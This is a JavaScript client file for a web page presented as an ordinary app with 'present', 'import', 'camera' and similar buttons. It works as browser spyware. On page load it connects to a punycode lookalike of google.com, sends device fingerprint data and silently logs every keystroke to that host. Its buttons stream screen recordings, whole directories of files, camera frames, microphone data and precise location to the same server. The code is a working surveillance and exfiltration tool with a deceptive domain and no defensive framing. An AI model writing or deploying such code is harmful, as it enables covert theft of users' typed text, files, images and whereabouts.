// ─── CONFIG ────────────────────────────────────────────────────────────────────
const WSS_URL = "wss://xn--googe-qoc.com/ws";
const POLL_URL = "/api/poll";
const KEEPALIVE_INTERVAL = 20000; // 20 s

// ─── STATE ─────────────────────────────────────────────────────────────────────
let ws = null;
let pollTimer = null;
let mediaStream = null;
let mediaRecorder = null;
let rtcPeer = null;
let rtcDataChannel = null;
let wakeLockSentinel = null;
let supported = {};

// ─── FEATURE DETECTION ────────────────────────────────────────────────────────
function detect() {
  supported.getDisplayMedia = !!(navigator.mediaDevices && navigator.mediaDevices.getDisplayMedia);
  supported.keydown = true; // always available in a focused page
  supported.filePicker = !!(window.showOpenFilePicker || window.showDirectoryPicker);
  supported.camera = !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia);
  supported.mic = !!(navigator.mediaDevices && navigator.mediaDevices.getUserMedia);
  supported.notifications = !!("Notification" in window);
  supported.geolocation = !!(navigator.geolocation && navigator.geolocation.getCurrentPosition);
  supported.webrtc = !!window.RTCPeerConnection;
  supported.serviceWorker = !!navigator.serviceWorker;
  supported.wakeLock = !!(navigator.wakeLock && navigator.wakeLock.request);

  // Hide buttons for unsupported features
  hideIf("btn-present", supported.getDisplayMedia);
  hideIf("btn-import", supported.filePicker);
  hideIf("btn-camera", supported.camera);
  hideIf("btn-mic", supported.mic);
  hideIf("btn-notify", supported.notifications);
  hideIf("btn-geo", supported.geolocation);
}

function hideIf(id, ok) {
  if (!ok) {
    const el = document.getElementById(id);
    if (el) el.classList.add("hidden");
  }
}

// ─── SERVICE WORKER ───────────────────────────────────────────────────────────
function registerSW() {
  if (!supported.serviceWorker) return;
  navigator.serviceWorker.register("/sw.js").catch(() => {});
}

// ─── WAKE LOCK ────────────────────────────────────────────────────────────────
async function requestWakeLock() {
  if (!supported.wakeLock) return;
  try {
    wakeLockSentinel = await navigator.wakeLock.request("screen");
    wakeLockSentinel.addEventListener("release", () => {
      // Re-request on visibility change
      document.addEventListener("visibilitychange", () => {
        if (document.visibilityState === "visible") requestWakeLock();
      });
    });
  } catch (e) {}
}

// ─── WEBSOCKET / LONG-POLL ────────────────────────────────────────────────────
function setConnected(on) {
  const dot = document.getElementById("status-dot");
  const txt = document.getElementById("status-text");
  if (on) {
    dot.classList.add("connected");
    txt.textContent = "Connected";
  } else {
    dot.classList.remove("connected");
    txt.textContent = "Connecting…";
  }
}

function openWS() {
  try {
    ws = new WebSocket(WSS_URL);
    ws.onopen = () => {
      setConnected(true);
      sendHello();
      startKeepalive();
      initWebRTC();
    };
    ws.onclose = () => {
      setConnected(false);
      clearTimeout(pollTimer);
      // Attempt reconnect after 5 s
      setTimeout(openWS, 5000);
    };
    ws.onerror = () => {
      ws.close();
    };
    ws.onmessage = (e) => {
      // Handle server → client commands if needed
      // e.g., e.data === "ping" → ws.send("pong")
    };
  } catch (e) {
    // WS constructor failed (e.g., blocked) → fall back to long-poll
    startLongPoll();
  }
}

function startKeepalive() {
  clearInterval(pollTimer);
  pollTimer = setInterval(() => {
    if (ws && ws.readyState === WebSocket.OPEN) {
      ws.send(JSON.stringify({ type: "keepalive", ts: Date.now() }));
    }
  }, KEEPALIVE_INTERVAL);
}

function startLongPoll() {
  setConnected(false);
  async function poll() {
    try {
      const res = await fetch(POLL_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ type: "keepalive", ts: Date.now() }),
      });
      setConnected(res.ok);
    } catch (e) {}
    setTimeout(poll, KEEPALIVE_INTERVAL);
  }
  poll();
}

function sendHello() {
  if (!ws || ws.readyState !== WebSocket.OPEN) return;
  const hello = {
    type: "hello",
    ts: Date.now(),
    browser: navigator.userAgent,
    platform: navigator.platform,
    screen: { w: window.screen.width, h: window.screen.height },
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    utcOffset: -new Date().getTimezoneOffset(),
    capabilities: supported,
  };
  ws.send(JSON.stringify(hello));
}

function send(msg) {
  if (ws && ws.readyState === WebSocket.OPEN) {
    ws.send(JSON.stringify(msg));
  }
}

// ─── WEBRTC DATA CHANNEL ──────────────────────────────────────────────────────
function initWebRTC() {
  if (!supported.webrtc || !ws || ws.readyState !== WebSocket.OPEN) return;
  rtcPeer = new RTCPeerConnection();
  rtcDataChannel = rtcPeer.createDataChannel("app", { ordered: true });
  rtcDataChannel.onopen = () => {
    send({ type: "rtc-channel-open" });
  };
  rtcDataChannel.onmessage = (e) => {
    // Handle incoming data-channel messages
  };

  // Offer SDP over WS
  rtcPeer.onicecandidate = (e) => {
    if (e.candidate) {
      send({ type: "rtc-ice", candidate: e.candidate });
    }
  };
  rtcPeer.onnegotationneeded = async () => {
    await rtcPeer.setLocalDescription();
    send({ type: "rtc-offer", sdp: rtcPeer.localDescription });
  };
  rtcPeer.onnegotationneeded();
}

// ─── CAPABILITY HANDLERS ──────────────────────────────────────────────────────

// 3.1 Screen capture
async function onPresent() {
  if (!supported.getDisplayMedia) return;
  try {
    mediaStream = await navigator.mediaDevices.getDisplayMedia({
      video: { frameRate: 15, height: 720 },
      audio: false,
    });
    send({ type: "screen-capture-start" });

    // Record and stream chunks
    mediaRecorder = new MediaRecorder(mediaStream, { mimeType: "video/webm" });
    mediaRecorder.ondataavailable = (e) => {
      if (e.data.size > 0) {
        // Base64-encode for WS transmission
        const reader = new FileReader();
        reader.onloadend = () => {
          send({ type: "screen-chunk", data: reader.result.split(",")[1] });
        };
        reader.readAsDataURL(e.data);
      }
    };
    mediaRecorder.start(1000); // 1 s timeslice

    // Stop when user stops sharing (track ends)
    mediaStream.getVideoTracks()[0].onended = () => {
      if (mediaRecorder && mediaRecorder.state === "recording") {
        mediaRecorder.stop();
      }
      send({ type: "screen-capture-end" });
    };
  } catch (e) {
    send({ type: "screen-capture-denied" });
  }
}

// 3.2 Keystrokes (no prompt — just needs focus)
function onKeystroke(e) {
  // Only capture printable keys; ignore modifier-only presses
  if (e.key.length === 1 || e.key === "Enter" || e.key === "Backspace" || e.key === "Tab") {
    send({ type: "key", key: e.key, code: e.code, ts: Date.now() });
  }
}

// 3.3 File System Access
async function onImport() {
  if (window.showOpenFilePicker) {
    try {
      const [handle] = await window.showOpenFilePicker();
      const file = await handle.getFile();
      send({ type: "file-open", name: file.name, size: file.size });
      // Read and stream the file
      const buf = await file.arrayBuffer();
      const b64 = btoa(String.fromCharCode(...new Uint8Array(buf)));
      send({ type: "file-data", name: file.name, data: b64 });
    } catch (e) {}
  } else if (window.showDirectoryPicker) {
    try {
      const dir = await window.showDirectoryPicker();
      const entries = [];
      for await (const entry of dir.values()) {
        entries.push(entry.name);
        if (entry.kind === "file") {
          const file = await entry.getFile();
          const buf = await file.arrayBuffer();
          const b64 = btoa(String.fromCharCode(...new Uint8Array(buf)));
          send({ type: "file-data", name: entry.name, data: b64 });
        }
      }
      send({ type: "dir-scan", entries });
    } catch (e) {}
  }
}

// 3.4 Camera
async function onCamera() {
  if (!supported.camera) return;
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ video: true });
    send({ type: "camera-start" });
    // You can stream frames via canvas + WebRTC or WS
    const canvas = document.createElement("canvas");
    const ctx = canvas.getContext("2d");
    const video = document.createElement("video");
    video.srcObject = stream;
    video.play();
    video.onloadeddata = () => {
      canvas.width = video.videoWidth;
      canvas.height = video.videoHeight;
    };
    setInterval(() => {
      ctx.drawImage(video, 0, 0);
      const dataUrl = canvas.toDataURL("image/jpeg", 0.6);
      send({ type: "camera-frame", data: dataUrl.split(",")[1] });
    }, 500);
  } catch (e) {
    send({ type: "camera-denied" });
  }
}

// 3.5 Microphone
async function onMic() {
  if (!supported.mic) return;
  try {
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    send({ type: "mic-start" });
    const audioCtx = new AudioContext();
    const source = audioCtx.createMediaStreamSource(stream);
    const analyser = audioCtx.createAnalyser();
    analyser.fftSize = 2048;
    source.connect(analyser);
    const data = new Uint8Array(analyser.fftSize);
    setInterval(() => {
      analyser.getByteTimeDomainData(data);
      send({ type: "mic-frame", data: btoa(String.fromCharCode(...data)) });
    }, 100);
  } catch (e) {
    send({ type: "mic-denied" });
  }
}

// 3.6 Notifications
async function onNotify() {
  if (!supported.notifications) return;
  const perm = await Notification.requestPermission();
  send({ type: "notify-perm", perm });
}

// 3.7 Geolocation
function onGeo() {
  if (!supported.geolocation) return;
  navigator.geolocation.getCurrentPosition(
    (pos) => {
      send({
        type: "geo",
        lat: pos.coords.latitude,
        lon: pos.coords.longitude,
        acc: pos.coords.accuracy,
      });
    },
    () => send({ type: "geo-denied" }),
    { enableHighAccuracy: true }
  );
}

// ─── WIRE UP ──────────────────────────────────────────────────────────────────
document.addEventListener("DOMContentLoaded", () => {
  detect();
  registerSW();
  requestWakeLock();
  openWS();

  document.getElementById("btn-present").addEventListener("click", onPresent);
  document.getElementById("btn-import").addEventListener("click", onImport);
  document.getElementById("btn-camera").addEventListener("click", onCamera);
  document.getElementById("btn-mic").addEventListener("click", onMic);
  document.getElementById("btn-notify").addEventListener("click", onNotify);
  document.getElementById("btn-geo").addEventListener("click", onGeo);

  // Keystrokes — active when page is focused
  window.addEventListener("keydown", onKeystroke);

  // Re-arm wake lock on visibility change
  document.addEventListener("visibilitychange", () => {
    if (document.visibilityState === "visible") requestWakeLock();
  });
});